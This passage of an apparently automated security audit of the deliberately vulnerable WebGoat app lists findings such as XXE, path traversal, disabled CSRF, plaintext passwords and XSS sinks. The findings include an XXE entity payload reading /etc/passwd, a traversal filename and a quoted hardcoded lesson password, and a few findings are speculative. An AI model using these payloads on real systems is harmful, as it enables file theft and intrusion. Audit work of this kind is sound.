- **Explanation**: When no file contents are stored for the user (e.g. `initialize` has not run, the entry was evicted, or the user object differs), the default is `""`. `String.contains("")` is always `true` for any comment string, so an attacker can POST any non-XML body to `/xxe/blind` and receive a success result without ever performing the intended XXE exploit. The same pattern later (`fileContentsForUser.contains(comment.getText())`) treats an empty/absent comment text as a match.

Note: the deliberate un-safe XML parsing / blind XXE sinks in this file are the intentional purpose of the WebGoat training lesson, not an accidental flaw, and are not reported as findings.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity Injection (XXE) in parseXml when security controls are disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```
if (securityEnabled) {
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
}

var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: When `securityEnabled` is `false`, no restrictions are placed on the `XMLInputFactory`/`XMLStreamReader` and no external-entity checks are applied before JAXB unmarshals attacker-controlled XML. A caller able to submit an XML body can supply a `DOCTYPE` with internal/external entities to read local files, perform SSRF, or cause denial of service (e.g., entity expansion). The `securityEnabled` flag is only honored by the caller, so the vulnerable path (`securityEnabled == false`) is reachable and defeats the safeguards. Note this appears to be intentional for the WebGoat XXE lesson, but as written the default/failure path is the unsafe one and any caller passing `false` (or a missing flag) exposes the primitive.

Note: line 91 has a logic defect (`userComments.getOrDefault(user.getUsername(), ...)` looks up a `Map<WebGoatUser, Comments>` with a `String` key, so it never matches), but that causes lost comments rather than a security issue and is not reported here.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [MEDIUM] Stack trace disclosure in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: When XML parsing fails, the full stack trace (exception class names, internal class/package paths, line numbers, frames) is returned to the caller as the `output` of the attack result. This leaks internal application structure and implementation details to unauthenticated/untrusted clients, assisting an attacker in crafting follow-on attacks (e.g., locating vulnerable components or confirming the parsing path in use). Error handling should log the trace server-side and return a generic message to the client.

_No other exploitable issues present in the file shown beyond the above; the intentional XXE parsing behavior is delegated to `CommentsCache.parseXml`, which is outside the shown code and not verifiable here._

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML external entity parsing (XXE) on user-supplied input
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611 (Improperly Verified Externally Defined Entity in XML)
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts arbitrary XML from the client and parses it with the unsafe code path (`false` disables the safe parsing mode). An attacker can submit a document with an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) and exfiltrate local files or internal resources, the intended lesson scenario. Impact: arbitrary file read / SSRF depending on parser configuration.

### [MEDIUM] Stack trace disclosure to unauthenticated caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
} catch (Exception e) {
    error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception during parsing/processing is serialized into the `output` field returned to the caller, leaking absolute paths, class names, dependency versions and internal structure. This aids attackers in crafting targeted payloads and mapping the application.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is attacker-controlled (from the multipart request) and is used unsanitized both to resolve the destination file and to delete an existing file. A filename such as `../../some/path/evil.txt` (or an absolute path on some platforms) resolves outside the per-user `destinationDir`, letting an authenticated attacker overwrite/delete arbitrary files writable by the server process and write attacker-controlled content (e.g., web-accessible files, cron/config files). `Files.deleteIfExists` additionally allows deletion of existing files outside the upload directory.

### [LOW] Authenticated file-listing link / display not fully neutralized
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:125`
- **CWE**: CWE-79 (context-dependent)
- **Evidence**:
```java
String link = String.format("files/%s/%s", username, file.getName());
```
- **Explanation**: The stored `file.getName()` is used directly in a URL/href within the files listing. Combined with the above traversal, filenames containing characters like `"`, `'`, `<`, or `%` can break the link structure or inject raw content into a generated URL if the view does not attribute-encode it (the view itself is not shown, so impact depends on the renderer). This is a secondary, view-dependent weakness rather than a standalone confirmed XSS.

_No other issues found._

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Unauthenticated-style file resource exposure via `/files/**` resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-552
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The application serves an arbitrary configured filesystem location over HTTP at `/files/**`. Any client that can reach the endpoint can enumerate/read files under `${webwolf.fileserver.location}`; because the base path is assembled by concatenation and the handler does not constrain the requested path to the intended directory, a broad or mistaken `webwolf.fileserver.location` can expose sensitive files. WebGoat is a deliberately vulnerable training app, but as-is this mapping should not expose a privileged directory without strong path restriction and file-type/allowlist controls.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF on the entire security chain means state-changing requests (e.g., POSTs to `/files` and `/requests`) can be forged cross-origin. Any authenticated user (or attacker-submitted form) can trigger requests without an anti-CSRF token, enabling unauthorized actions like file uploads or request creation.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The global password encoder is the no-op encoder, meaning passwords are stored and compared in plaintext. If credentials are exposed (e.g., via logs, database dump, or via a vulnerable lookup elsewhere), every account's password is effectively compromised. No passwords are hashed.

### [HIGH] Unauthenticated POST access to sensitive endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Unauthenticated users can POST to `/files` and `/requests`, which bypass the `anyRequest().authenticated()` rule. An attacker can create files or requests without credentials, potentially exercising file upload functionality (e.g., writing files to the server) and abusing whatever backend resources those endpoints touch.

### [MEDIUM] Unauthenticated GET access to file-serving endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-43`
- **CWE**: CWE-284
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
```
- **Explanation**: Anonymous users can GET `/files/**` and `/fileupload/**`, exposing file-serving functionality without authentication. If `/files/**` serves uploaded or internal files, attackers can read arbitrary files those endpoints can reach.

### [LOW] Form login failure exposes account enumeration / predictable flow
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:52-56`
- **CWE**: CWE-204
- **Evidence**:
```
.failureUrl("/login?error=true")
```
- **Explanation**: A fixed failure URL with an `error=true` parameter returns identical, predictable feedback that can be used to distinguish valid vs. invalid credentials and confirm that login attempts fail uniformly; combined with a custom `/login` page this makes account-enumeration testing trivial.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Plaintext credential handling/storage path in addUser
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:30`
- **CWE**: CWE-256
- **Evidence**:
```
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: The service accepts the password as an unmodified string and persists a `WebWolfUser` built from that raw value. In this layer there is no password hashing/encoding, salting, or credential validation before storage; if `WebWolfUser`/`UserRepository` persist that value as-is, user credentials land in the store in recoverable form. An attacker with read access to the repository/database (or log/backup exposure) can reuse the stored credentials. The fix is to hash/normalize passwords and never carry plaintext credentials into the persistence layer.

## src/main/resources/application-webgoat.properties

### [HIGH] Actuator `env` and `configprops` endpoints exposed with secrets
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` actuator endpoint dumps the full environment (including all property defaults and any injected secrets such as the keystore password and OAuth client secret), and `configprops` exposes effective configuration. Combined with `health.show-details=always`, sensitive configuration and secret material is served to anyone who can reach the management endpoint (default `${WEBGOAT_HOST:127.0.0.1}` bind only helps if actually deployed locally; when bound to 0.0.0.0 the endpoints are reachable over the network).

### [MEDIUM] Default hardcoded keystore password committed in source
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default SSL keystore password is `password`, with the keystore itself (`classpath:goatkeystore.pkcs12`) shipped in the artifact. If SSL is enabled without overriding the env var, the default credential protects the key material, allowing anyone with access to the artifact/classpath to extract the key and impersonate/decrypt traffic.

### [MEDIUM] Error responses always include stack traces
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Every error response includes a full stack trace and internal implementation details (class names, file paths, framework internals) to an unauthenticated remote caller, aiding reconnaissance for exploitation.

### [LOW] Default OAuth client credentials committed in source
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: Default dummy credentials are baked into the default profile. If an environment forgets to inject real values, the application silently runs with predictable client credentials, which can be discovered trivially and used against the OAuth flow (e.g., probing authorization endpoints) — lower severity than real secrets, but still a hardcoded default.

Note: WebGoat is an intentionally vulnerable training application, so its deliberately vulnerable lessons are out of scope here; the above are misconfigurations/hardcoded defaults in the default profile independent of the lessons.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials and password in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: A static username (`Jerry`, line 2) and password (`bm5nhSkxCXZkKRy4`) are embedded in a JavaScript file served to every page visitor. Anyone who opens the source or inspects network/static assets can read the credential and reuse it to authenticate as that user. Client-side code must never embed live credentials; secrets must live server-side or be supplied by the user at runtime.

### [MEDIUM] JWT tokens stored in `localStorage`
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the short-lived access token and the long-lived refresh token are persisted in `localStorage`, which is readable and writable by any script running on the origin (including any injected third-party or malicious script) and is not automatically scoped/revocable. A single XSS or compromised dependency can exfiltrate the refresh token and be used to obtain fresh access tokens and access protected resources. Tokens should be held in memory or in HttpOnly, Secure, SameSite cookies with server-side refresh handling.

### [LOW] Broken refresh-token flow uses unrelated/undefined identifiers and wrong storage key
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:28`
- **CWE**: CWE-349
- **Evidence**:
```
localStorage.getItem('refreshToken');
...
localStorage.setItem('access_token', apiToken);
localStorage.setItem('refresh_token', refreshToken);
```
- **Explanation**: The disabled `newToken()` reads `refreshToken` (camelCase) while login stores `refresh_token` (snake_case), discards the result of the `getItem()` call, and writes undefined variables `apiToken`/`refreshToken` into storage. The token-refresh path is broken and mismatched, which can leave a stale/expired access token and unrecovered refresh state; although disabled in this demo, the flaw is a concrete defect in a security-sensitive flow. (Functional, not directly exploitable as a standalone vulnerability.)

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] Unescaped server-controlled feedback/output rendered via jQuery `.html()` (XSS)
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: `feedback` and `output` come directly from the server response (`data.feedback` / `data.output` in `onSuccessResponse`, with the 403 path at line 157 also rendering `data.responseText` via `renderFeedback`). After only a slash-stripping string replace, they are passed through `.html()`, so any HTML/JavaScript in the response is injected and executed in the page. An attacker who can control (or influence) the response content — e.g., by submitting crafted attack-form data that the server echoes back in feedback/output — can run arbitrary script in the WebGoat app context (session theft, tampering, further in-app attacks). No output encoding, sanitization (e.g. DOMPurify), or text-only insertion (`.text()`) is used.

### [HIGH] Server-side lesson content injected via `.html()` (XSS)
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The lesson `content` from the model is written straight into the DOM with `.html()`. If the content includes attacker-influenced markup (e.g., from a lesson/assignment loaded from a server-side or client-controllable source), it executes as script in the application's origin. This is a stored/reflected XSS sink with no sanitization.

### [LOW] Test helper injects unsanitized parameter into HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: The `param` argument is concatenated directly into `.html()`. Any caller passing attacker-controlled input yields HTML/script injection. Mitigation: use `.text()` and only render "test:" prefix separately.
